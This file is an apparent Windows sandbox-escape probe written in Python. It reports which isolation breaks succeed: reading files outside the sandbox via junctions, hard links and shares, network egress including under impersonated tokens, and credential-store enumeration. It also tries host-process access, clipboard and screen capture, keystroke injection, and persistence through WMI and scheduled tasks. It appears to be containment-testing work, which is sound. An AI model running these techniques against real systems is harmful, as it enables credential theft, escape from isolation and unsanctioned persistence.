"""Tries to leave the sandbox. All data is invented. Prints one line per attempt."""
import ctypes as C, ctypes.wintypes as W, json, os, socket, subprocess, sys, time
import encodings.idna  # loaded before any impersonation
k = C.WinDLL('kernel32', use_last_error=True); a = C.WinDLL('advapi32', use_last_error=True)
k.GetCurrentThread.restype = W.HANDLE; k.GetCurrentProcess.restype = W.HANDLE
a.ImpersonateAnonymousToken.argtypes = [W.HANDLE]
cfg = json.load(open('cfg.json')); mode = sys.argv[1]
def say(name, reached, detail=''): print(json.dumps([name, 'REACHED' if reached else 'blocked', str(detail)[:140]]), flush=True)
def attempt(name, f):
    try: r = f(); say(name, True, r)
    except BaseException as e: say(name, False, f'{type(e).__name__}: {e}')
def read(p): return lambda: open(p).read()[:40]
def write(p):
    def f():
        open(p, 'w').write('x'); os.remove(p); return p
    return f
def tcp(h, p):
    def f():
        s = socket.create_connection((h, p), 3); s.close(); return f'{h}:{p}'
    return f
def impersonated(kind, f):
    def g():
        if kind == 'anon':
            if not a.ImpersonateAnonymousToken(k.GetCurrentThread()): raise OSError('no anon ' + str(C.get_last_error()))
        else:
            t = W.HANDLE(); a.OpenProcessToken(W.HANDLE(k.GetCurrentProcess()), 0xF, C.byref(t))
            n = W.DWORD(); a.GetTokenInformation(t, 1, None, 0, C.byref(n)); b = C.create_string_buffer(n.value)
            if not a.GetTokenInformation(t, 1, b, n, C.byref(n)): raise OSError('token info')
            r = W.HANDLE(); d = W.HANDLE()
            if not a.CreateRestrictedToken(t, 0, 1, b, 0, None, 0, None, C.byref(r)): raise OSError('restrict ' + str(C.get_last_error()))
            if not a.DuplicateTokenEx(r, 0xF01FF, None, 2, 2, C.byref(d)): raise OSError('dup ' + str(C.get_last_error()))
            if not a.SetThreadToken(None, d): raise OSError('set ' + str(C.get_last_error()))
        try: return f()
        finally: a.RevertToSelf()
    return g
def udp():
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.settimeout(3)
    s.sendto(b'\x12\x34\x01\0\0\1\0\0\0\0\0\0\7example\3com\0\0\1\0\1', ('8.8.8.8', 53)); return len(s.recv(512))
def cred():
    p = C.c_void_p()
    if not a.CredReadW('vibeprobe', 1, 0, C.byref(p)): raise OSError('CredRead ' + str(C.get_last_error()))
    return 'credential read'
def creds():
    n = W.DWORD(); p = C.c_void_p()
    if not a.CredEnumerateW(None, 0, C.byref(n), C.byref(p)): raise OSError('CredEnumerate ' + str(C.get_last_error()))
    return f'{n.value} credentials'
def injunction():
    subprocess.run(['cmd', '/c', 'mklink', '/J', 'mylink', cfg['outside']], capture_output=True)
    return open(r'mylink\secret.txt').read()
def openproc():
    h = k.OpenProcess(0x1F0FFF, False, cfg['hostPid'])
    if not h: raise OSError('OpenProcess ' + str(C.get_last_error()))
    return 'full access to the host process'
def link():
    os.link(cfg['outside'] + r'\secret.txt', 'hard.txt'); return open('hard.txt').read()
def ps(c):
    def f():
        r = subprocess.run(['powershell', '-NoProfile', '-STA', '-Command', c], capture_output=True, text=True, timeout=40)
        if r.returncode or not r.stdout.strip(): raise OSError(r.stderr.strip()[:110] or 'empty')
        return r.stdout.strip()
    return f
u = C.WinDLL('user32', use_last_error=True); g32 = C.WinDLL('gdi32')
u.GetClipboardData.restype = W.HANDLE; u.GetDC.restype = W.HDC; k.GlobalLock.restype = C.c_void_p; k.GlobalLock.argtypes = [W.HANDLE]
g32.CreateCompatibleDC.restype = W.HDC; g32.CreateCompatibleDC.argtypes = [W.HDC]; g32.CreateCompatibleBitmap.restype = W.HBITMAP; g32.CreateCompatibleBitmap.argtypes = [W.HDC, C.c_int, C.c_int]
g32.SelectObject.argtypes = [W.HDC, W.HANDLE]; g32.BitBlt.argtypes = [W.HDC] + [C.c_int] * 4 + [W.HDC, C.c_int, C.c_int, W.DWORD]; g32.GetPixel.argtypes = [W.HDC, C.c_int, C.c_int]; g32.GetPixel.restype = W.DWORD
def clip():
    if not u.OpenClipboard(None): raise OSError('OpenClipboard ' + str(C.get_last_error()))
    h = u.GetClipboardData(13)
    if not h: raise OSError('GetClipboardData ' + str(C.get_last_error()))
    return f'{len(C.wstring_at(k.GlobalLock(h)))} characters'
def shot():
    d = u.GetDC(None); m = g32.CreateCompatibleDC(d); b = g32.CreateCompatibleBitmap(d, 400, 300); g32.SelectObject(m, b)
    if not g32.BitBlt(m, 0, 0, 400, 300, d, 0, 0, 0xCC0020): raise OSError('BitBlt refused')
    c = {g32.GetPixel(m, x, y) for x in range(0, 400, 20) for y in range(0, 300, 20)}
    if len(c) < 2: raise OSError(f'image with one colour {c}')
    return f'{len(c)} colours'
def titles():
    r = []
    def f(h, _):
        b = C.create_unicode_buffer(200); u.GetWindowTextW(h, b, 200); r.append(b.value); return True
    u.EnumWindows(C.WINFUNCTYPE(W.BOOL, W.HWND, W.LPARAM)(f), 0); r = [x for x in r if x]
    if not r: raise OSError('no titles')
    return f'{len(r)} titles'
def keys():
    b = (C.c_byte * 40)(); b[0] = 1; b[8] = 0x87 - 256; n = u.SendInput(1, b, 40)
    if not n: raise OSError('SendInput ' + str(C.get_last_error()))
    return 'sent'
if mode == 'attack':
    print(json.dumps(['whoami', 'info', subprocess.run(['whoami'], capture_output=True, text=True).stdout.strip()]))
    print(json.dumps(['host env var', 'info', os.environ.get('PROBE_SECRET', 'not visible')]))
    o, h = cfg['outside'], cfg['home']
    attempt('read outside', read(o + r'\secret.txt')); attempt('read in user profile', read(h + r'\probe-secret.txt'))
    attempt('read through host junction', read(r'link\secret.txt')); attempt('read through own junction', injunction)
    attempt('read over local share', read(r'\\127.0.0.1\probeshare\secret.txt'))
    attempt('read over LAN share', read(rf"\\{cfg['lan']}\probeshare\secret.txt"))
    attempt('list user profile', lambda: len(os.listdir(h)))
    for n, d in [('outside', o), ('user profile', h), ('C root', 'C:'), ('ProgramData', r'C:\ProgramData'), ('Public', r'C:\Users\Public'), ('Windows Temp', r'C:\Windows\Temp')]: attempt('write ' + n, write(d + r'\probe-w.txt'))
    attempt('write through host junction', write(r'link\probe-w.txt')); attempt('write over local share', write(r'\\127.0.0.1\probeshare\w.txt'))
    nets = [('internet', '1.1.1.1', 443), ('LAN', cfg['lan'], cfg['port']), ('loopback', '127.0.0.1', cfg['port'])]
    for n, i, p in nets: attempt('tcp ' + n, tcp(i, p))
    attempt('tcp loopback v6', tcp('::1', cfg['port'])); attempt('udp dns 8.8.8.8', udp); attempt('name lookup', lambda: socket.gethostbyname('example.com'))
    for kind in ('anon', 'denyonly'):
        for n, i, p in nets: attempt(f'tcp {n} as {kind}', impersonated(kind, tcp(i, p)))
    attempt('credential store', cred); attempt('credential list', creds)
    attempt('credential files', lambda: os.listdir(h + r'\AppData\Local\Microsoft\Credentials'))
    attempt('open host process', openproc)
    attempt('hard link to outside', link)
    attempt('host named pipe', lambda: open(r'\\.\pipe\vibeprobe', 'rb').read(8))
    attempt('clipboard', clip); attempt('screenshot', shot); attempt('window titles', titles); attempt('key injection', keys)
elif mode == 'screen':
    import threading
    def name(h):
        b = C.create_unicode_buffer(100); u.GetUserObjectInformationW(h, 2, b, 200, None); return b.value
    u.GetProcessWindowStation.restype = W.HANDLE; u.GetThreadDesktop.restype = W.HANDLE; u.OpenWindowStationW.restype = W.HANDLE; u.OpenDesktopW.restype = W.HANDLE
    for f in (u.SetProcessWindowStation, u.SetThreadDesktop): f.argtypes = [W.HANDLE]
    u.GetUserObjectInformationW.argtypes = [W.HANDLE, C.c_int, C.c_void_p, W.DWORD, C.c_void_p]
    t = W.HANDLE(); a.OpenProcessToken(W.HANDLE(k.GetCurrentProcess()), 8, C.byref(t)); q = C.create_string_buffer(256); z = W.DWORD(); w = W.LPWSTR()
    if a.GetTokenInformation(t, 31, q, 256, C.byref(z)) and C.cast(q, C.POINTER(C.c_void_p))[0]:
        a.ConvertSidToStringSidW(C.c_void_p(C.cast(q, C.POINTER(C.c_void_p))[0]), C.byref(w)); print('package', w.value, flush=True)
    q = C.create_string_buffer(8192)
    if a.GetTokenInformation(t, 30, q, 8192, C.byref(z)): print('set capabilities', C.cast(q, C.POINTER(W.DWORD))[0], flush=True)
    print('desktop', name(u.GetProcessWindowStation()), name(u.GetThreadDesktop(k.GetCurrentThreadId())), flush=True)
    attempt('screenshot', shot); attempt('clipboard', clip); attempt('window titles', titles); attempt('key injection', keys)
    def back(acc):
        def f():
            out = []
            def g():
                try:
                    st = u.OpenWindowStationW('WinSta0', False, acc)
                    if not st: raise OSError('OpenWindowStation ' + str(C.get_last_error()))
                    if not u.SetProcessWindowStation(st): raise OSError('SetProcessWindowStation ' + str(C.get_last_error()))
                    d = u.OpenDesktopW('Default', 0, False, acc)
                    if not d: raise OSError('OpenDesktop ' + str(C.get_last_error()))
                    if not u.SetThreadDesktop(d): raise OSError('SetThreadDesktop ' + str(C.get_last_error()))
                    out.append(shot())
                except OSError as e: out.append(e)
            t = threading.Thread(target=g); t.start(); t.join()
            if isinstance(out[0], OSError): raise out[0]
            return out[0]
        return f
    attempt('return to the user desktop (max access)', back(0x02000000)); attempt('return to the user desktop (read)', back(0x1))
    def child():
        class SI(C.Structure): _fields_ = [('cb', W.DWORD), ('r', W.LPWSTR), ('d', W.LPWSTR), ('t', W.LPWSTR), ('n', W.DWORD * 8), ('w', W.WORD * 2), ('r2', C.c_void_p), ('h', W.HANDLE * 3)]
        si = SI(); si.cb = C.sizeof(si); si.d = r'WinSta0\Default'; pi = (W.HANDLE * 3)()
        c = C.create_unicode_buffer(f'"{sys.executable}" attack.py shotfile')
        if not k.CreateProcessW(None, c, None, None, False, 0, None, None, C.byref(si), C.byref(pi)): raise OSError('CreateProcess ' + str(C.get_last_error()))
        time.sleep(4); r = open('shot.txt').read()
        if 'colours' not in r: raise OSError(r)
        return r
    if os.path.exists('shot.txt'): os.remove('shot.txt')
    attempt('child process on the user desktop', child)
elif mode == 'shotfile':
    try: r = shot()
    except OSError as e: r = str(e)
    open('shot.txt', 'w').write(r)
elif mode == 'linger':
    beat = os.path.abspath('beat.py'); py = sys.executable
    def run(name, args, flags):
        try: subprocess.Popen(args, creationflags=flags, stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL); print('started', name, flush=True)
        except OSError as e: print('no', name, e, flush=True)
    run('detached', [py, beat, 'detached'], 0x8 | 0x200); run('breakaway', [py, beat, 'breakaway'], 0x8 | 0x01000000)
    ps = f'''$r=([wmiclass]'Win32_Process').Create('"{py}" "{beat}" wmi'); 'result ' + $r.ReturnValue'''
    cim = f'''$r=Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{{CommandLine='"{py}" "{beat}" cim'}} -ErrorAction Stop; 'result ' + $r.ReturnValue'''
    com = f'''$l=New-Object -ComObject WbemScripting.SWbemLocator; $s=$l.ConnectServer('.','root\\cimv2'); $r=$s.Get('Win32_Process').Create('"{py}" "{beat}" com'); 'result ' + $r'''
    for n, c in [('cim', ['powershell', '-NoProfile', '-Command', cim]), ('wmi com', ['powershell', '-NoProfile', '-Command', com]), ('wmi', ['powershell', '-NoProfile', '-Command', ps]), ('schtasks', ['schtasks', '/create', '/f', '/tn', 'vibeprobe', '/sc', 'once', '/st', '23:59', '/tr', f'"{py}" "{beat}" task']), ('schrun', ['schtasks', '/run', '/tn', 'vibeprobe'])]:
        try:
            r = subprocess.run(c, capture_output=True, text=True, timeout=20); print(n, r.returncode, (r.stdout + r.stderr).strip()[-150:].replace('\n', ' '), flush=True)
        except Exception as e: print(n, 'failed', e, flush=True)
    print('waiting', flush=True); time.sleep(120)
elif mode == 'mem':
    keep = []
    for i in range(25): keep.append(bytearray(os.urandom(1024)) * 102400); print((i + 1) * 100, 'MB', flush=True)
